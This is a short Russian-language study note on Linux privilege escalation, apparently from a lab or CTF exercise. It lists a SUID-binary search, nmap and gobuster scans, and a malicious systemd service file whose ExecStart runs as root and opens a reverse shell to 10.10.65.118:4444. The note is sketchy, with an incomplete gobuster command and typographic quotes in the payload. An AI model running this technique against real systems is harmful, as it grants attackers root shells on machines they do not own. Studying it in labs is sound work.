---
title: "Повышение привилегии"
id: note-01
created: "26.11.2025 20:02"
category: "06_Linux и повышение привилегий"
tags:
  - иб/linux
  - privesc
---

> [!info] Навигация
> [[🏠 Главная — База знаний ИБ|🏠 Главная]] · Категория: `06_Linux и повышение привилегий` · Дата: `26.11.2025 20:02`

# Повышение привилегии

Поиск SUID-бинарников в linux. 

find -perm -u=s -type f 2>/dev/null

мы перейдем в GTFOBINS и найдем Systemctl

Scan the box
nmap -sV MACHINE_IP.


 Пример:
gobuster dir -u http://MACHINE_IP:3333 -w 
Мы создаем файл сервиса для systemd (менеджера служб в Linux). В данном случае — access.service.
изменить его на наш IP-адрес и порт
[unit]
Description=root
[Service]
Type=simple
User=root
ExecStart=/bin/bash -c ‘bash -i >& /dev/tcp/10.10.65.118/4444 0>&1’
[Install]
WantedBy=multi-user.target
